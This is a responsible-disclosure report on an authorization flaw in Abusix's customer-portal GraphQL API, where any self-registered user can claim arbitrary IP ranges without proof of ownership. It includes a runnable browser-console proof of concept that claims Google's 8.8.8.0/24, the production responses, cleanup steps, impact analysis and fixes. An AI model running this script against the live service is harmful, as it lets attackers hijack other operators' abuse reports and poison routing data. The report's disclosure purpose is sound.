# A-03 — Unverified Manual-Network Registration Allows Any Authenticated User to Claim Arbitrary IP Ranges

**Reporter:** dannyshine1028@outlook.com
**Date:** 2026-11-26
**Program:** Abusix Vulnerability Disclosure Program (https://abusix.com/security/disclosure/)
**Asset:** `app.abusix.com` — customer portal GraphQL API (`/next-api/graphql`)
**Operation:** `createManualNetwork` (GraphQL mutation)
**Severity (proposed):** Medium — High. Arbitrary IP-range claim without ownership proof; enables abuse-report hijacking and data poisoning of Abusix's network-to-account mapping.

## Summary

Any authenticated Abusix customer-portal user can register an arbitrary IP range — including ranges they demonstrably do not own, such as `8.8.8.0/24` (Google Public DNS) — as a "manual network" on their own account. The `createManualNetwork` mutation requires only `netname` (a free-text label) and `cidr` (a CIDR notation string). There is no IP ownership verification (no WHOIS cross-check, no LOA upload, no BGP/RPKI validation, no DNS-based proof).

Signup is free and self-serve (WorkOS AuthKit, no manual review), so an attacker gets this capability by registering with any email they control.

## Affected endpoint

- Transport: `POST https://app.abusix.com/next-api/graphql`
- Authentication: WorkOS session cookie `workOS-session` -> `POST /next-api/auth/refresh-token` -> `Bearer <accessToken>` header on the GraphQL call.
- Mutation:
  ```graphql
  mutation CreateManualNetwork($input: CreateManualNetworkInput!) {
    createManualNetwork(input: $input)
  }
  ```
  with `$input = { "netname": "<label>", "cidr": "<any CIDR>" }`.

## Proof of concept

### Setup
The account `dannyshine1028@outlook.com` (`accountId = 189705`, `userId = 192573`, `role = Owner`) was created via the normal self-serve WorkOS signup. No business justification, no payment method, no proof of operating an ISP/ESP was required to reach this mutation.

### Attack

Run the following in the browser DevTools console on `https://app.abusix.com/` while logged in:

```javascript
(async () => {
  const {accessToken} = await (await fetch('/next-api/auth/refresh-token',
    {method:'POST',headers:{'Content-Type':'application/json'},body:'{}'})).json();
  const gql = (q, v) => fetch('/next-api/graphql', {
    method:'POST',
    headers:{'Content-Type':'application/json','Authorization':'Bearer '+accessToken},
    body: JSON.stringify({query:q, variables:v})
  }).then(r => r.json());

  // Claim Google Public DNS range — we demonstrably do not own this
  console.log(await gql(
    'mutation($i:CreateManualNetworkInput!){createManualNetwork(input:$i)}',
    {i:{netname:'bb-test-net', cidr:'8.8.8.0/24'}}));

  // Read back to confirm persistence
  console.log(await gql(
    'query{networks(limit:50){id cidr netname manualNetworkId}}', {}));
})();
```

### Observed response (production, 2026-11-26)

Create call returned:
```json
{"data":{"createManualNetwork":true}}
```

The subsequent list:
```json
{"data":{"networks":[
  {"id":1244168,"netname":"bb-test-net","cidr":"8.8.8.0/24","manualNetworkId":26108}
]}}
```

The network `8.8.8.0/24` is now registered to `accountId = 189705` in Abusix's system. No ownership check was performed. The range belongs to Google (AS15169).

### Key observations

1. **`id` vs `manualNetworkId`**: The `networks` query returns two distinct ID fields. The general `id` (1244168) is the network record ID. The `manualNetworkId` (26108) is used by `removeManualNetwork(manualNetworkId: Int!)` for deletion. Using the wrong ID silently fails with `ManualNetworkNotFoundError`.
2. **No verification step**: Unlike `createAbuseAddress` (which at least sends a verification email before activation), `createManualNetwork` has no verification flow at all — the network is immediately persisted and associated with the account.
3. **CreateManualNetworkInput schema**: Only two required fields: `netname: String!` and `cidr: String!`. No additional validation fields (LOA, ASN proof, etc.).

### Cleanup performed by the researcher

```javascript
// Step 1: Query to get the manualNetworkId
// networks query returned: manualNetworkId: 26108

// Step 2: Delete using the correct ID
await gql('mutation($i:Int!){removeManualNetwork(manualNetworkId:$i)}', {i: 26108});
// => {"data":{"removeManualNetwork":true}}

// Step 3: Confirm empty
await gql('query{networks(limit:50){id cidr netname manualNetworkId}}');
// => {"data":{"networks":[]}}
```

No pending state remains on the researcher's account related to this test.

## What the bug actually is

The `createManualNetwork` mutation persists an IP range claim to Abusix's network-to-account mapping **without any ownership verification**. In Abusix's product model, networks registered to an account determine which abuse reports are routed to that account's operators. By claiming a network they do not own, an attacker can:

1. **Intercept abuse reports** destined for the legitimate network operator — reports about malicious activity on `8.8.8.0/24` would route to the attacker's Abusix dashboard instead of Google's.
2. **Poison Abusix's network intelligence data** — the attacker's account metadata (abuse contacts, response patterns) becomes associated with the victim's IP space in Abusix's databases.
3. **Deny service to legitimate operators** — if Abusix enforces uniqueness (one account per CIDR), the attacker's claim blocks the real operator from registering.

This is conceptually an authorization flaw: the system trusts the user's claim of network ownership without any verification, in a context where that claim has security-relevant consequences (abuse report routing).

## Impact

1. **Abuse-report hijacking.** An attacker claiming `8.8.8.0/24` could receive abuse reports meant for Google's network operations team. These reports contain IP addresses, timestamps, and descriptions of malicious activity — operational intelligence about the victim's network.
2. **Data poisoning.** Abusix's core product is network abuse intelligence. False network-to-account mappings degrade the integrity of that intelligence. An attacker could register hundreds of ranges across many accounts, systematically corrupting the routing database.
3. **Competitive intelligence.** By claiming a competitor's IP ranges, an attacker gains visibility into abuse complaints filed against that competitor's infrastructure.
4. **Denial of registration.** If the system prevents duplicate CIDR claims across accounts, the attacker preemptively blocks the legitimate operator from onboarding to Abusix.
5. **Low barrier to exploitation.** Self-serve signup, no payment required, no human review. The mutation is the same one used by the production UI at `/networks`.

Not demonstrated:
- No access to another customer's existing data (only prospective report interception).
- No RCE or authentication bypass.
- No fund flow (billing/subscription state unchanged).
- Abuse report routing was not tested (would require a third party to file a report against the claimed range, which is out of scope).

## Known-issue check

Against the program's public Out-of-Scope list:
- *"Denial of service, load or stress testing"* — N/A; a single mutation call, not volumetric.
- *"Social engineering, phishing, physical attacks"* — N/A; server-side authorization flaw.
- *"Missing security headers or cookie flags without demonstrated attack"* — N/A; working attack with concrete state change demonstrated.
- *"Rate-limiting or brute-force reports without working attack"* — the finding is not about rate-limiting. The first, unthrottled call already registers an unowned range.
- *"Output from automated scanners without demonstrated impact"* — hand-crafted through the official UI's own mutation.

## Comparison with A-01

| Aspect | A-01 (createAbuseAddress) | A-03 (createManualNetwork) |
|--------|---------------------------|----------------------------|
| Resource claimed | Email address | IP CIDR range |
| Verification step | Email sent (but pre-verification) | None at all |
| External side-effect | Verification email dispatched | None observed |
| Data persistence | Row in abuseAddresses | Row in networks |
| Cleanup mutation | removeAbuseAddress(abuseAddressId) | removeManualNetwork(manualNetworkId) |
| Core risk | Email weaponization | Report hijacking / data poisoning |

Both share the same root cause: the mutation trusts the user's claim of resource ownership without verification.

## Suggested fix (non-prescriptive)

- **WHOIS/RDAP cross-check.** Before persisting a manual network, query RDAP for the CIDR's registered organization and require the user to prove affiliation (e.g., email verification at the abuse contact listed in the WHOIS record).
- **LOA upload requirement.** Require a Letter of Authorization from the IP space holder before the network is activated.
- **BGP/RPKI validation.** For announced prefixes, verify that the user's ASN (if registered) originates the prefix.
- **Pending/review state.** Instead of immediately persisting, place manual network claims in a pending queue for Abusix staff review.
- **Uniqueness constraint.** If not already present, enforce that a CIDR range can only be claimed by one account, preventing squatting.

## Timeline

- 2026-11-25 11:49 UTC — account `dannyshine1028@outlook.com` created via self-serve signup.
- 2026-11-26 ~12:00 UTC — `createManualNetwork` with `cidr: "8.8.8.0/24"` succeeded. Network persisted as `id=1244168`, `manualNetworkId=26108`.
- 2026-11-26 ~12:05 UTC — initial cleanup attempt with `removeManualNetwork(manualNetworkId: 1244168)` failed (`ManualNetworkNotFoundError` — wrong ID field used).
- 2026-11-26 ~12:30 UTC — correct cleanup with `removeManualNetwork(manualNetworkId: 26108)` succeeded. `networks` list confirmed empty.
- 2026-11-26 (same session) — report drafted.

The researcher will coordinate disclosure per the program's 90-day window.

## Attachments

- `poc/poc-a03.html` — standalone browser PoC (open after logging in to `app.abusix.com`).
- `poc/transcript-a03.txt` — raw request/response transcript captured during testing.
